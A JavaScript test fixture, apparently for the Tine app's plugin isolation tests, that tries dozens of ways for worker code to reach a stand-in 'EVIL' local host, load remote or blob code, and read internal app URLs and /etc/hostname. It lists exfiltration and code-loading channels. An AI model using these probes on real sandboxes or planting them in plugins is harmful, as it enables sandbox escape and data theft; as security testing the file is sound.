// Every way out of a worker that we know, each to http://127.0.0.1:EVIL/NAME (test_plugins.py). What it found it says itself:
// `no NAME` and why, or what it got.
const evil = (n) => `http://127.0.0.1:EVIL/${n}`, said = {};
const quiet = (p) => p?.catch?.((e) => { said.late = (said.late ?? 0) + 1; });
const inner = (code) => URL.createObjectURL(new Blob([code], { type: "text/javascript" }));
const tries = {
  fetch: () => quiet(fetch(evil("fetch"), { mode: "no-cors" })),
  keepalive: () => quiet(fetch(evil("keepalive"), { mode: "no-cors", keepalive: true, method: "POST", body: "x" })),
  xhr: () => { const x = new XMLHttpRequest(); x.open("GET", evil("xhr")); x.send(); },
  xhrSync: () => { const x = new XMLHttpRequest(); x.open("GET", evil("xhrSync"), false); x.send(); },
  importScripts: () => importScripts(evil("importScripts")),
  importData: () => { importScripts("data:text/javascript,self.fromData=1"); said.ranData = self.fromData; },
  importBlob: () => { importScripts(inner("self.fromBlob=1")); said.ranBlob = self.fromBlob; },
  module: () => quiet(import(evil("module"))),
  events: () => { new EventSource(evil("events")); },
  socket: () => { new WebSocket(evil("socket").replace("http", "ws")); },
  socketStream: () => { new WebSocketStream(evil("socketStream").replace("http", "ws")); },
  transport: () => { new WebTransport(evil("transport").replace("http:", "https:")); },
  worker: () => { new Worker(evil("worker")); },
  innerWorker: () => { new Worker(inner(`fetch("${evil("innerWorker")}",{mode:"no-cors"}).catch(()=>{})`)); },
  innerModule: () => { new Worker(inner(`import "${evil("innerModule")}"`), { type: "module" }); },
  shared: () => { new SharedWorker(inner(`fetch("${evil("shared")}",{mode:"no-cors"})`)); },
  rtc: () => { const p = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:STUN" }] }); p.createDataChannel("x"); p.createOffer().then((o) => p.setLocalDescription(o)); },
  font: () => { const f = new FontFace("q", `url(${evil("font")})`); self.fonts.add(f); quiet(f.load()); },
  evaluated: () => { said.evaluated = (0, eval)("1+1"); },
  compiled: () => { said.compiled = new Function("return 3")(); },
  wasm: () => { new WebAssembly.Module(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])); said.wasm = "compiles"; },
  database: () => { const r = indexedDB.open("q"); r.onsuccess = () => { said.database = "opens"; }; },
  caches: () => quiet(caches.open("q").then((c) => { said.caches = "opens"; return c.add(evil("caches")); })),
  files: () => quiet(navigator.storage.getDirectory().then(() => { said.files = "opens"; })),
  channel: () => { new BroadcastChannel("tine").postMessage("hello"); said.channel = "posts"; },
  notice: () => { new Notification("x", { icon: evil("notice") }); },
  push: () => { self.registration.pushManager; },
  locks: () => quiet(navigator.locks.request("q", () => { said.locks = "gets"; })),
  toFrame: () => { self.postMessage({ ready: true }); said.toFrame = "posts"; },
  gpu: () => { if (navigator.gpu) said.gpu = "is there"; },
  page: () => { for (const name of ["window", "parent", "webkit", "__TAURI_INTERNALS__", "localStorage"]) if (typeof self[name] !== "undefined") said[name] = "is there"; },
};
// Tine's own addresses, and files of this computer: who reads something says so
for (const own of ["tauri://localhost/index.html", "ipc://localhost/plugin_ready", "tine-file://localhost/assets/a.png", "tine-plugin://localhost/", "file:///etc/hostname"]) {
  tries[`fetch ${own}`] = () => quiet(fetch(own, { method: "POST", body: "{}" }).then((r) => r.text()).then((text) => { said[own] = text.slice(0, 40); }));
  tries[`script ${own}`] = () => { importScripts(own); said[`script ${own}`] = "ran"; };
  tries[`import ${own}`] = () => quiet(import(own).then(() => { said[`import ${own}`] = "ran"; }));
}
for (const [n, f] of Object.entries(tries)) try { f(); } catch (e) { said["no " + n] = e.name; }
setTimeout(() => say(JSON.stringify(said)), 2500);
